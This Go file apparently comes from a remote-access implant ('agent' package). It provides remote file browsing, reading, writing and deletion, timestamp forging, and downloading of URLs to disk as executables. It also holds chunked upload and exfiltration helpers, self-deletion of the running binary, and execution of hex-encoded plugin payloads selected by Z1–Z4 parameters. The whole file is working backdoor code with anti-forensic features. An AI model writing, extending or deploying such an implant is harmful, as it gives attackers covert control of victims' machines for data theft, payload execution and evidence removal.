package agent

import (
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"os"
	"runtime"
	"strconv"
	"strings"
	"time"
)

const fileTimeLayout = "2006-01-02 15:04:05"

func getDiskResp() string {
	if runtime.GOOS == "windows" {
		drives := windowsDrivesString()
		return "\t" + drives + "\t"
	}
	return "\t/\t"
}

func listDir(path string) (string, error) {
	entries, err := os.ReadDir(path)
	if err != nil {
		return "", err
	}
	var sb strings.Builder
	for _, e := range entries {
		info, ierr := e.Info()
		if ierr != nil {
			continue
		}
		name := e.Name()
		if e.IsDir() {
			name += "/"
		}
		mode := fmt.Sprintf("%04o", info.Mode().Perm())
		sb.WriteString(fmt.Sprintf("%s\t%s\t%d\t%s\n", name, info.ModTime().Format(fileTimeLayout), info.Size(), mode))
	}
	return sb.String(), nil
}

func readFileAll(path string) ([]byte, error) { return os.ReadFile(path) }

func writeFileAll(path string, data []byte) error { return os.WriteFile(path, data, 0644) }

func mkdirOne(path string) error { return os.Mkdir(path, 0755) }

func moveFile(src, dst string) error { return os.Rename(src, dst) }

func setModifyTime(path, s string) error {
	t, err := time.ParseInLocation(fileTimeLayout, s, time.Local)
	if err != nil {
		return err
	}
	return os.Chtimes(path, t, t)
}

func removePath(path string) error {
	// 对齐原版：非空目录递归删除，不存在路径返回成功。
	return os.RemoveAll(path)
}

func wgetFile(rawURL, dest string) error {
	// 流式落盘，避免整文件读进内存及 60s 总超时对大文件下载的截断。
	tr := &http.Transport{ResponseHeaderTimeout: 30 * time.Second}
	client := &http.Client{Transport: tr}
	resp, err := client.Get(rawURL)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode >= 400 {
		return fmt.Errorf("http status %d", resp.StatusCode)
	}
	f, err := os.OpenFile(dest, os.O_CREATE|os.O_TRUNC|os.O_WRONLY, 0755)
	if err != nil {
		return err
	}
	_, err = io.Copy(f, resp.Body)
	cerr := f.Close()
	if err != nil {
		return err
	}
	return cerr
}

func uploadChunk(b64, dest string) error {
	data, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		return err
	}
	f, err := os.OpenFile(dest, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return err
	}
	if _, err := f.Write(data); err != nil {
		f.Close()
		return err
	}
	return f.Close()
}

func downloadChunk(path, offStr string) ([]byte, error) {
	off, _ := strconv.ParseInt(offStr, 10, 64)
	f, err := os.Open(path)
	if err != nil {
		return wrapErr(err), nil
	}
	defer f.Close()
	fi, err := f.Stat()
	if err != nil {
		return wrapErr(err), nil
	}
	if off >= fi.Size() {
		return []byte("<--end"), nil
	}
	buf := make([]byte, 0x100000)
	n, rerr := f.ReadAt(buf, off)
	if n == 0 {
		if rerr == nil || rerr == io.EOF {
			return []byte("<--end"), nil
		}
		return wrapErr(rerr), nil
	}
	return buf[:n], nil
}

func selfDelete() error {
	exe, err := os.Executable()
	if err != nil {
		return err
	}
	if runtime.GOOS == "windows" {
		// Windows 运行中的 exe 不能按原名直接 unlink，先同目录改名释放原名再后台无窗口延时清理临时文件
		return platformSelfDelete(exe)
	}
	_ = os.Remove(exe)
	return nil
}

// runPlugin：Z1=hex(plugin payload)，Z2=进程名/文件名，Z3=参数，Z4="true" 表示 .net。
func runPlugin(hexData, name, procArg, isNet string) (string, error) {
	data, err := hex.DecodeString(hexData)
	if err != nil {
		return "", err
	}
	return runPluginPlatform(data, name, procArg, isNet)
}
